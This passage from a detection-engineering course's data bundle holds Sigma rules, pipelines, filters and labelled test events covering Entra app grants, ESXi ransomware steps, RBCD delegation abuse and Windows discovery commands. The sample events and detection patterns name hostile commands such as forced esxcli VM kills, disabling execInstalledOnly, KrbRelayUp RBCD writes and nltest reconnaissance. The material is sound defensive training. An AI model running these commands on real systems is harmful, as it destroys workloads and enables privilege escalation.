  {"_expect": false, "_note": "A management script renames a log file", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WmiPrvSE.exe", "SourceFilename": "C:\\\\ProgramData\\\\Contoso\\\\agent.log", "TargetFilename": "C:\\\\ProgramData\\\\Contoso\\\\agent.log.1"}
]
`}],"advanced/midnight-blizzard":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`App granted privileged app permissions`,rule:`title: App granted privileged app permissions
logsource:
  product: azure
  service: auditlogs
detection:
  selection:
    properties.message: Add app role assignment to service principal
  condition: selection
level: high
`,pipelines:[{yaml:`name: Entra ID audit logs in Sentinel
priority: 100
transformations:
  - id: auditlogs_flatten
    type: field_name_mapping
    mapping:
      TargetResources.modifiedProperties.newValue: TargetResources
postprocessing:
  - id: auditlogs_table
    type: replace
    pattern: '^'
    replacement: "AuditLogs\\n| where "
`,target:`kusto`}],filters:[],targets:[`kusto`,`splunk`,`esql`],events:`[
  {"_expect": true, "_note": "The legacy test app grants a new app full_access_as_app", "OperationName": "Add app role assignment to service principal", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"app": {"displayName": "Legacy Test App", "servicePrincipalId": "4a1d7c2e-3b6f-4e90-8d15-2c7b9e0f6a31"}}, "TargetResources": [{"displayName": "Office 365 Exchange Online", "type": "ServicePrincipal", "modifiedProperties": [{"displayName": "AppRole.Value", "newValue": "\\"full_access_as_app\\""}, {"displayName": "ServicePrincipal.DisplayName", "newValue": "\\"Mailbox Sync Utility\\""}, {"displayName": "ServicePrincipal.ObjectID", "newValue": "\\"b3e8f1a6-7c24-4d59-9a0e-5f1c2d8b4e67\\""}]}]},
  {"_expect": true, "_note": "A second app gets Graph Mail.ReadWrite as an app role", "OperationName": "Add app role assignment to service principal", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "svc-consent@contoso.com", "ipAddress": "203.0.113.77"}}, "TargetResources": [{"displayName": "Microsoft Graph", "type": "ServicePrincipal", "modifiedProperties": [{"displayName": "AppRole.Value", "newValue": "\\"Mail.ReadWrite\\""}, {"displayName": "ServicePrincipal.DisplayName", "newValue": "\\"Calendar Helper\\""}, {"displayName": "ServicePrincipal.ObjectID", "newValue": "\\"0f2a9c47-6e1b-4d83-b5a2-7c9e3f1d8b05\\""}]}]},
  {"_expect": false, "_note": "The HR app gets User.Read.All for its directory sync", "OperationName": "Add app role assignment to service principal", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "carol@contoso.com", "ipAddress": "192.0.2.11"}}, "TargetResources": [{"displayName": "Microsoft Graph", "type": "ServicePrincipal", "modifiedProperties": [{"displayName": "AppRole.Value", "newValue": "\\"User.Read.All\\""}, {"displayName": "ServicePrincipal.DisplayName", "newValue": "\\"Contoso HR Sync\\""}, {"displayName": "ServicePrincipal.ObjectID", "newValue": "\\"9d4c1b7e-2a58-4f36-8e0b-3c6f5a1d7e92\\""}]}]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`App granted mailbox-wide app permission`,rule:`title: App granted mailbox-wide app permission
id: 3f6b2d84-9c1e-4a7f-b5d2-8e0c4a1f7b93
logsource:
  product: azure
  service: auditlogs
detection:
  selection:
    OperationName: Add app role assignment to service principal
    Result: success
  selection_role:
    TargetResources.modifiedProperties.newValue|contains:
      - 'full_access_as_app'
      - 'Mail.Read'
      - 'Mail.Send'
      - 'MailboxSettings.ReadWrite'
      - 'Files.Read.All'
      - 'Sites.Read.All'
  condition: all of selection*
level: high
`,pipelines:[{yaml:`name: Entra ID audit logs in Sentinel
priority: 100
transformations:
  - id: auditlogs_flatten
    type: field_name_mapping
    mapping:
      TargetResources.modifiedProperties.newValue: TargetResources
postprocessing:
  - id: auditlogs_table
    type: replace
    pattern: '^'
    replacement: "AuditLogs\\n| where "
`,target:`kusto`}],filters:[`title: Contoso approved mailbox apps
logsource:
  product: azure
  service: auditlogs
filter:
  rules:
    - 3f6b2d84-9c1e-4a7f-b5d2-8e0c4a1f7b93 # App granted mailbox-wide app permission
  selection:
    TargetResources.modifiedProperties.newValue|contains: '6e0b3d9a-1f47-4c82-a5e3-8b2d7f4c1a96' # Contoso Mail Backup
  condition: not selection
`],targets:[`kusto`,`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "The legacy test app grants a new app full_access_as_app", "OperationName": "Add app role assignment to service principal", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"app": {"displayName": "Legacy Test App", "servicePrincipalId": "4a1d7c2e-3b6f-4e90-8d15-2c7b9e0f6a31"}}, "TargetResources": [{"displayName": "Office 365 Exchange Online", "type": "ServicePrincipal", "modifiedProperties": [{"displayName": "AppRole.Value", "newValue": "\\"full_access_as_app\\""}, {"displayName": "ServicePrincipal.DisplayName", "newValue": "\\"Mailbox Sync Utility\\""}, {"displayName": "ServicePrincipal.ObjectID", "newValue": "\\"b3e8f1a6-7c24-4d59-9a0e-5f1c2d8b4e67\\""}]}]},
  {"_expect": true, "_note": "A second app gets Graph Mail.ReadWrite as an app role", "OperationName": "Add app role assignment to service principal", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "svc-consent@contoso.com", "ipAddress": "203.0.113.77"}}, "TargetResources": [{"displayName": "Microsoft Graph", "type": "ServicePrincipal", "modifiedProperties": [{"displayName": "AppRole.Value", "newValue": "\\"Mail.ReadWrite\\""}, {"displayName": "ServicePrincipal.DisplayName", "newValue": "\\"Calendar Helper\\""}, {"displayName": "ServicePrincipal.ObjectID", "newValue": "\\"0f2a9c47-6e1b-4d83-b5a2-7c9e3f1d8b05\\""}]}]},
  {"_expect": false, "_note": "The HR app gets User.Read.All for its directory sync", "OperationName": "Add app role assignment to service principal", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "carol@contoso.com", "ipAddress": "192.0.2.11"}}, "TargetResources": [{"displayName": "Microsoft Graph", "type": "ServicePrincipal", "modifiedProperties": [{"displayName": "AppRole.Value", "newValue": "\\"User.Read.All\\""}, {"displayName": "ServicePrincipal.DisplayName", "newValue": "\\"Contoso HR Sync\\""}, {"displayName": "ServicePrincipal.ObjectID", "newValue": "\\"9d4c1b7e-2a58-4f36-8e0b-3c6f5a1d7e92\\""}]}]},
  {"_expect": false, "_note": "The approved backup service is granted full_access_as_app again", "OperationName": "Add app role assignment to service principal", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "carol@contoso.com", "ipAddress": "192.0.2.11"}}, "TargetResources": [{"displayName": "Office 365 Exchange Online", "type": "ServicePrincipal", "modifiedProperties": [{"displayName": "AppRole.Value", "newValue": "\\"full_access_as_app\\""}, {"displayName": "ServicePrincipal.DisplayName", "newValue": "\\"Contoso Mail Backup\\""}, {"displayName": "ServicePrincipal.ObjectID", "newValue": "\\"6e0b3d9a-1f47-4c82-a5e3-8b2d7f4c1a96\\""}]}]},
  {"_expect": false, "_note": "A grant that failed", "OperationName": "Add app role assignment to service principal", "Category": "ApplicationManagement", "Result": "failure", "InitiatedBy": {"user": {"userPrincipalName": "svc-consent@contoso.com", "ipAddress": "203.0.113.77"}}, "TargetResources": [{"displayName": "Office 365 Exchange Online", "type": "ServicePrincipal", "modifiedProperties": [{"displayName": "AppRole.Value", "newValue": "\\"full_access_as_app\\""}]}]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`new-credentials-on-an-existing-app`,text:`New credentials on an existing app`},title:`Credential added to an existing app`,rule:`title: Credential added to an existing app
id: 8d2a7e15-4b9c-4f06-a3e1-6c5b0d9f2a74
logsource:
  product: azure
  service: auditlogs
detection:
  selection:
    OperationName|contains:
      - 'Add service principal credentials'
      - 'Certificates and secrets management'
    Result: success
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`kusto`,`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "A new client secret on the legacy test app", "OperationName": "Update application - Certificates and secrets management ", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "test-admin@contoso.com", "ipAddress": "198.51.100.23"}}, "TargetResources": [{"displayName": "Legacy Test App", "type": "Application"}]},
  {"_expect": true, "_note": "A certificate added to a service principal", "OperationName": "Add service principal credentials", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "svc-consent@contoso.com", "ipAddress": "203.0.113.77"}}, "TargetResources": [{"displayName": "Mailbox Sync Utility", "type": "ServicePrincipal"}]},
  {"_expect": false, "_note": "An engineer updates an app's reply URL", "OperationName": "Update application", "Category": "ApplicationManagement", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "carol@contoso.com", "ipAddress": "192.0.2.11"}}, "TargetResources": [{"displayName": "Contoso Portal", "type": "Application"}]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`mailbox-reads-over-ews`,text:`Mailbox reads over EWS`},title:`App reads mail over EWS`,rule:`title: App reads mail over EWS
name: ews_app_mail_read
logsource:
  product: m365
  service: exchange
detection:
  selection:
    Operation: MailItemsAccessed
    ClientInfoString|startswith: 'Client=WebServices;ExchangeWebServices'
    ClientAppId|exists: true
  condition: selection
level: low
---
title: One app reads many mailboxes over EWS
correlation:
  type: value_count
  rules:
    - ews_app_mail_read
  group-by:
    - ClientAppId
  timespan: 10m
  condition:
    field: MailboxOwnerUPN
    gte: 5
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`],events:`[
  {"_expect": true, "_note": "Mailbox Sync Utility reads the CEO's mailbox over EWS", "Operation": "MailItemsAccessed", "Workload": "Exchange", "MailboxOwnerUPN": "ceo@contoso.com", "ClientAppId": "c7e2a915-4d3b-4f68-b0a1-9e5d2c7f3b84", "AppId": "c7e2a915-4d3b-4f68-b0a1-9e5d2c7f3b84", "ClientInfoString": "Client=WebServices;ExchangeWebServices/1.0", "ClientIPAddress": "203.0.113.140"},
  {"_expect": true, "_note": "The same app reads a security lead's mailbox from another address", "Operation": "MailItemsAccessed", "Workload": "Exchange", "MailboxOwnerUPN": "seclead@contoso.com", "ClientAppId": "c7e2a915-4d3b-4f68-b0a1-9e5d2c7f3b84", "AppId": "c7e2a915-4d3b-4f68-b0a1-9e5d2c7f3b84", "ClientInfoString": "Client=WebServices;ExchangeWebServices/1.0", "ClientIPAddress": "198.51.100.61"},
  {"_expect": false, "_note": "Alice reads her own mail in Outlook on the web", "Operation": "MailItemsAccessed", "Workload": "Exchange", "MailboxOwnerUPN": "alice@contoso.com", "ClientInfoString": "Client=OWA;Action=ViaProxy", "ClientIPAddress": "192.0.2.40"},
  {"_expect": false, "_note": "Alice sends a message", "Operation": "Send", "Workload": "Exchange", "MailboxOwnerUPN": "alice@contoso.com", "ClientInfoString": "Client=OWA;Action=ViaProxy", "ClientIPAddress": "192.0.2.40"}
]
`,replay:`[
  {"note": "One app reads five mailboxes in four minutes", "alert": true, "every": "1m", "events": [
    {"_times": 5, "Operation": "MailItemsAccessed", "MailboxOwnerUPN": "user{n}@contoso.com", "ClientAppId": "c7e2a915-4d3b-4f68-b0a1-9e5d2c7f3b84", "ClientInfoString": "Client=WebServices;ExchangeWebServices/1.0"}
  ]},
  {"note": "A room-booking app reads its own mailbox fifty times", "alert": false, "every": "10s", "events": [
    {"_times": 50, "Operation": "MailItemsAccessed", "MailboxOwnerUPN": "rooms@contoso.com", "ClientAppId": "2b6d0f8e-91c4-4a57-8e3d-6f5a4c3b2d10", "ClientInfoString": "Client=WebServices;ExchangeWebServices/1.0"}
  ]}
]
`}],"advanced/esxi-ransomware":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`ESXi VM kill via esxcli`,rule:`title: ESXi VM kill via esxcli
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    Image|endswith: '/esxcli'
    CommandLine|contains|all:
      - 'vm process'
      - 'kill'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`secops@secops_udm`,`loki`,`athena`],events:`[
  {"_expect": true, "_note": "UNC3944-style mass power off over SSH", "host": "esxi01.contoso.com", "user": "root", "command": "vim-cmd vmsvc/power.off 12"},
  {"_expect": true, "_note": "Force kill of a running VM", "host": "esxi01.contoso.com", "user": "root", "command": "esxcli vm process kill --type=force --world-id=1053345"},
  {"_expect": true, "_note": "Kernel guard turned off before the reboot", "host": "esxi02.contoso.com", "user": "root", "command": "esxcli system settings kernel set -s execInstalledOnly -v FALSE"},
  {"_expect": false, "_note": "An admin lists VM network interfaces", "host": "esxi02.contoso.com", "user": "alice", "command": "esxcli network vm list"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`VM power off or kernel guard change in the ESXi shell`,rule:`title: VM power off or kernel guard change in the ESXi shell
id: 9d2f4c61-3b7a-4e15-8c0d-6a1e5f2b7c93
logsource:
  product: vmware
  service: esxi_shell
  definition: ESXi shell.log over syslog, parsed into host, user and command
detection:
  selection_power:
    command|contains:
      - 'vmsvc/power.off'
      - 'vmsvc/power.shutdown'
      - 'vm process kill'
  selection_guard:
    command|contains|all:
      - 'execInstalledOnly'
      - 'false'
  condition: 1 of selection_*
level: high
`,pipelines:[{yaml:`name: ESXi and vCenter logs in Splunk
priority: 100
transformations:
  - id: esxi_shell_index
    type: add_condition
    conditions:
      index: esxi
      sourcetype: 'esxi:shell'
    rule_conditions:
      - type: logsource
        product: vmware
        service: esxi_shell
  - id: vcenter_index
    type: add_condition
    conditions:
      index: esxi
      sourcetype: 'vcenter:events'
    rule_conditions:
      - type: logsource
        product: vmware
        service: vcenter_events
`,target:`splunk`},{yaml:`name: ESXi and vCenter logs in Elastic
priority: 100
transformations:
  - id: vmware_ecs
    type: field_name_mapping
    mapping:
      command: process.command_line
      user: user.name
      host: host.name
      event_type: event.action
    rule_conditions:
      - type: logsource
        product: vmware
postprocessing:
  - id: esxi_shell_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-vmware.esxi_shell-*'
    rule_conditions:
      - type: logsource
        product: vmware
        service: esxi_shell
  - id: vcenter_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-vmware.vcenter-*'
    rule_conditions:
      - type: logsource
        product: vmware
        service: vcenter_events
`,target:`esql`}],filters:[`title: Patch window VM shutdowns
logsource:
  product: vmware
  service: esxi_shell
filter:
  rules:
    - 9d2f4c61-3b7a-4e15-8c0d-6a1e5f2b7c93 # VM power off or kernel guard change in the ESXi shell
  selection:
    user: 'svc-vmmaint'
    command|startswith: 'vim-cmd vmsvc/power.shutdown '
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`athena`],events:`[
  {"_expect": true, "_note": "UNC3944-style mass power off over SSH", "host": "esxi01.contoso.com", "user": "root", "command": "vim-cmd vmsvc/power.off 12"},
  {"_expect": true, "_note": "Force kill of a running VM", "host": "esxi01.contoso.com", "user": "root", "command": "esxcli vm process kill --type=force --world-id=1053345"},
  {"_expect": true, "_note": "Kernel guard turned off before the reboot", "host": "esxi02.contoso.com", "user": "root", "command": "esxcli system settings kernel set -s execInstalledOnly -v FALSE"},
  {"_expect": false, "_note": "An admin lists VM network interfaces", "host": "esxi02.contoso.com", "user": "alice", "command": "esxcli network vm list"},
  {"_expect": false, "_note": "Patch automation shuts a VM down", "host": "esxi03.contoso.com", "user": "svc-vmmaint", "command": "vim-cmd vmsvc/power.shutdown 7"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`ssh-started-from-vcenter`,text:`SSH started from vCenter`},title:`SSH started on an ESXi host from vCenter`,rule:`title: SSH started on an ESXi host from vCenter
logsource:
  product: vmware
  service: vcenter_events
  definition: vCenter events over syslog, parsed into event_type, user, host and message
detection:
  selection:
    event_type:
      - 'vim.event.HostServiceStartedEvent'
      - 'vim.event.HostFirewallInfoChangedEvent'
      - 'esx.audit.ssh.enabled'
      - 'esx.audit.net.firewall.config.changed'
    message|contains: 'SSH'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`],events:`[
  {"_expect": true, "_note": "SSH turned on from the vCenter GUI", "event_type": "vim.event.HostServiceStartedEvent", "user": "CONTOSO\\\\temp-adm-bkdr", "host": "esxi01.contoso.com", "message": "Service SSH started on esxi01.contoso.com"},
  {"_expect": true, "_note": "SSH server firewall rule opened", "event_type": "vim.event.HostFirewallInfoChangedEvent", "user": "CONTOSO\\\\temp-adm-bkdr", "host": "esxi01.contoso.com", "message": "Firewall configuration has changed. Ruleset sshServer enabled"},
  {"_expect": true, "_note": "The vSphere 8 audit event for the same change", "event_type": "esx.audit.ssh.enabled", "user": "CONTOSO\\\\temp-adm-bkdr", "host": "esxi02.contoso.com", "message": "SSH access has been enabled"},
  {"_expect": false, "_note": "NTP restarted after a patch", "event_type": "vim.event.HostServiceStartedEvent", "user": "CONTOSO\\\\svc-vmmaint", "host": "esxi03.contoso.com", "message": "Service NTP Daemon started on esxi03.contoso.com"}
]
`}],"advanced/delegation-abuse":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`RBCD attribute written by a user`,rule:`title: RBCD attribute written by a user
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5136
    AttributeLDAPDisplayName: 'msDS-AllowedToActOnBehalfOfOtherIdentity'
  filter_machine:
    SubjectUserName|endswith: '$'
  condition: selection and not filter_machine
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "KrbRelayUp relays WS042$ to LDAP and writes RBCD on WS042 itself", "EventID": 5136, "SubjectUserName": "WS042$", "ObjectDN": "CN=WS042,OU=Workstations,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-3101)", "OperationType": "%%14674"},
  {"_expect": true, "_note": "rbcd.py from a Linux host, using hd_mlee's GenericWrite over SRV-FILE01", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=SRV-FILE01,OU=Servers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-3102)", "OperationType": "%%14674"},
  {"_expect": false, "_note": "The AD team lets SRV-APP01 delegate to the SQL server, as planned in the change ticket", "EventID": 5136, "SubjectUserName": "adm_kreyes", "ObjectDN": "CN=SRV-SQL01,OU=Servers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-2210)", "OperationType": "%%14674"},
  {"_expect": false, "_note": "rbcd.py removes its entry from SRV-FILE01 after the attack", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=SRV-FILE01,OU=Servers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-3102)", "OperationType": "%%14675"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`RBCD attribute added to a computer`,rule:`title: RBCD attribute added to a computer
id: 2f6d9c1e-8a4b-4e7f-b3d0-5c9a1e7f2b64
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5136
    AttributeLDAPDisplayName: 'msDS-AllowedToActOnBehalfOfOtherIdentity'
    OperationType: '%%14674'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Planned RBCD links
logsource:
  product: windows
  service: security
filter:
  rules:
    - 2f6d9c1e-8a4b-4e7f-b3d0-5c9a1e7f2b64 # RBCD attribute added to a computer
  sql_link:
    SubjectUserName: adm_kreyes
    ObjectDN: 'CN=SRV-SQL01,OU=Servers,DC=contoso,DC=com'
  condition: not sql_link
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "KrbRelayUp relays WS042$ to LDAP and writes RBCD on WS042 itself", "EventID": 5136, "SubjectUserName": "WS042$", "ObjectDN": "CN=WS042,OU=Workstations,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-3101)", "OperationType": "%%14674"},
  {"_expect": true, "_note": "rbcd.py from a Linux host, using hd_mlee's GenericWrite over SRV-FILE01", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=SRV-FILE01,OU=Servers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-3102)", "OperationType": "%%14674"},
  {"_expect": false, "_note": "The AD team lets SRV-APP01 delegate to the SQL server, as planned in the change ticket", "EventID": 5136, "SubjectUserName": "adm_kreyes", "ObjectDN": "CN=SRV-SQL01,OU=Servers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-2210)", "OperationType": "%%14674"},
  {"_expect": false, "_note": "rbcd.py removes its entry from SRV-FILE01 after the attack", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=SRV-FILE01,OU=Servers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-3102)", "OperationType": "%%14675"},
  {"_expect": true, "_note": "A stolen adm_kreyes session adds RBCD to a domain controller", "EventID": 5136, "SubjectUserName": "adm_kreyes", "ObjectDN": "CN=DC01,OU=Domain Controllers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-AllowedToActOnBehalfOfOtherIdentity", "AttributeValue": "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-1004336348-1177238915-682003330-3101)", "OperationType": "%%14674"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`new-machine-accounts`,text:`New machine accounts`},title:`Computer account created outside the join accounts`,rule:`title: Computer account created outside the join accounts
id: 7b3e1a9d-4c6f-4b2e-9d8a-1f5c7e3b9a20
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4741
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Domain join accounts
logsource:
  product: windows
  service: security
filter:
  rules:
    - 7b3e1a9d-4c6f-4b2e-9d8a-1f5c7e3b9a20 # Computer account created outside the join accounts
  join_accounts:
    SubjectUserName:
      - svc_domainjoin
      - ODJCONN01$
  condition: not join_accounts
`],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "KrbRelayUp -c creates KRBRELAYUP$ as the logged-on user", "EventID": 4741, "SubjectUserName": "jdoe", "SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-1104", "TargetUserName": "KRBRELAYUP$", "SamAccountName": "KRBRELAYUP$"},
  {"_expect": true, "_note": "A help desk analyst joins a laptop with their own account", "EventID": 4741, "SubjectUserName": "hd_mlee", "SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-1311", "TargetUserName": "WS101$", "SamAccountName": "WS101$"},
  {"_expect": false, "_note": "The domain join account used by the build task sequence", "EventID": 4741, "SubjectUserName": "svc_domainjoin", "SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-2001", "TargetUserName": "WS102$", "SamAccountName": "WS102$"},
  {"_expect": false, "_note": "The offline domain join connector creates an Autopilot device", "EventID": 4741, "SubjectUserName": "ODJCONN01$", "SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-2002", "TargetUserName": "AP-7F3K2$", "SamAccountName": "AP-7F3K2$"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`s4u2proxy-service-tickets`,text:`S4U2Proxy service tickets`},title:`S4U2Proxy ticket issued`,rule:`title: S4U2Proxy ticket issued
id: c1a8e5f2-3d7b-4a9c-8e6f-2b4d9a7c1e53
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4769
    Status: '0x0'
    TransmittedServices|contains: '@'
  filter_krbtgt:
    ServiceName: 'krbtgt'
  condition: selection and not filter_krbtgt
level: medium
`,pipelines:[],filters:[`title: Planned delegation front ends
logsource:
  product: windows
  service: security
filter:
  rules:
    - c1a8e5f2-3d7b-4a9c-8e6f-2b4d9a7c1e53 # S4U2Proxy ticket issued
  web_front_end:
    TransmittedServices: 'svc_web@CONTOSO.COM'
  condition: not web_front_end
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "S4U2Proxy as Administrator to WS042 through KRBRELAYUP$", "EventID": 4769, "Status": "0x0", "ServiceName": "WS042$", "TargetUserName": "Administrator@CONTOSO.COM", "TransmittedServices": "KRBRELAYUP$@CONTOSO.COM", "IpAddress": "::ffff:198.51.100.42"},
  {"_expect": false, "_note": "S4U2Self, KRBRELAYUP$ asks for a ticket to itself", "EventID": 4769, "Status": "0x0", "ServiceName": "KRBRELAYUP$", "TargetUserName": "KRBRELAYUP$@CONTOSO.COM", "TransmittedServices": "-", "IpAddress": "::ffff:198.51.100.42"},
  {"_expect": false, "_note": "The intranet app pool delegates amoss to SQL, as designed", "EventID": 4769, "Status": "0x0", "ServiceName": "svc_sql", "TargetUserName": "amoss@CONTOSO.COM", "TransmittedServices": "svc_web@CONTOSO.COM", "IpAddress": "::ffff:192.0.2.20"},
  {"_expect": false, "_note": "A user opens a file share", "EventID": 4769, "Status": "0x0", "ServiceName": "SRV-FILE01$", "TargetUserName": "amoss@CONTOSO.COM", "TransmittedServices": "-", "IpAddress": "::ffff:192.0.2.51"}
]
`}],platforms:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`one-rule`,text:`One rule`},title:`Windows discovery command`,rule:`title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\\whoami.exe'
      - '\\nltest.exe'
      - '\\systeminfo.exe'
      - '\\ipconfig.exe'
      - '\\net.exe'
      - '\\net1.exe'
      - '\\quser.exe'
  condition: selection
level: informational
`,pipelines:[],filters:[],targets:[`splunk@splunk_windows`,`esql@ecs_windows`,`kusto@microsoft_xdr`],events:`[
  {"_expect": true, "_note": "An attacker in jsmith's session runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": true, "_note": "An attacker in jsmith's session lists domain trusts with nltest", "Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\nltest.exe", "CommandLine": "nltest /domain_trusts"},
  {"_expect": false, "_note": "The user jsmith opens Notepad from the desktop", "Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\notepad.exe", "CommandLine": "notepad.exe"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`exclusions`,text:`Exclusions`},title:`Windows discovery command`,rule:`title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\\whoami.exe'
      - '\\nltest.exe'
      - '\\systeminfo.exe'
      - '\\ipconfig.exe'
      - '\\net.exe'
      - '\\net1.exe'
      - '\\quser.exe'
  condition: selection
level: informational
`,pipelines:[],filters:[`title: Admins and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\\adm-'
  selection_inventory:
    ParentImage: 'C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe'
  condition: not 1 of selection_*
`],targets:[`splunk@splunk_windows`,`esql@ecs_windows`],events:`[
